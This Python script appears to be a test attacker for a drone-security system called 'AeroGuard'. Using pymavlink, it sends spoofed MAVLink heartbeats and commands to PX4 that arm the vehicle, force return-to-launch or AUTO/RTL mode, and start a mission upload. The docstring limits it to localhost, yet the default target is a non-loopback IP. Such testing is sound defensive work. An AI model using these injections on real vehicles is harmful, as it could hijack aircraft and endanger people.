"""AeroGuard test attacker: injects crafted MAVLink into the local SITL.
For use ONLY against your own PX4 simulation on localhost."""
import argparse
import time

from pymavlink import mavutil


def connect(target, sysid, compid):
    """Open a MAVLink sender with a chosen fake identity."""
    m = mavutil.mavlink_connection(
        f"udpout:{target}", source_system=sysid, source_component=compid)
    return m


def attack_foreign_id(m):
    """A1: an unapproved identity sends an arm command to PX4."""
    for _ in range(5):
        m.mav.heartbeat_send(6, 8, 0, 0, 4)  # pretend to be a GCS
        m.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
            0, 1, 0, 0, 0, 0, 0, 0)          # try to arm the vehicle
        time.sleep(0.2)


def attack_spoof_gcs(m):
    """A2: copy the real GCS identity (255/190) from a different endpoint."""
    for _ in range(5):
        m.mav.heartbeat_send(6, 8, 0, 0, 4)
        m.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_NAV_RETURN_TO_LAUNCH,
            0, 0, 0, 0, 0, 0, 0, 0)          # force the vehicle home
        time.sleep(0.2)


def attack_fake_setmode(m):
    """A3: force a mode change (AUTO/RTL) while the vehicle is flying."""
    AUTO_RTL = 0x05040000  # PX4 custom_mode for AUTO/RTL
    base = mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED
    for _ in range(5):
        m.mav.heartbeat_send(6, 8, 0, 0, 4)
        m.mav.set_mode_send(1, base, AUTO_RTL)
        time.sleep(0.3)


def attack_fake_mission(m):
    """A4: start a mission upload (MISSION_COUNT) with a spoofed identity."""
    for _ in range(5):
        m.mav.heartbeat_send(6, 8, 0, 0, 4)
        m.mav.mission_count_send(1, 1, 2, 0)  # claim a 2-waypoint mission
        time.sleep(0.2)


def attack_role_violation(m):
    """A6: a compromised companion (allowed identity, offboard role) tries to arm."""
    for _ in range(5):
        m.mav.heartbeat_send(18, 8, 0, 0, 4)  # onboard computer heartbeat
        m.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
            0, 1, 0, 0, 0, 0, 0, 0)           # arming is outside its role
        time.sleep(0.2)


ATTACKS = {"foreign_id": attack_foreign_id, "spoof_gcs": attack_spoof_gcs, "fake_setmode": attack_fake_setmode, "fake_mission": attack_fake_mission, "role_violation": attack_role_violation}

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("attack", choices=ATTACKS)
    ap.add_argument("--target", default="172.20.148.93:18570")
    ap.add_argument("--sysid", type=int, default=99)
    ap.add_argument("--compid", type=int, default=1)
    args = ap.parse_args()
    m = connect(args.target, args.sysid, args.compid)
    print(f"sending {args.attack} as {args.sysid}/{args.compid} to {args.target}")
    ATTACKS[args.attack](m)
    print("done")
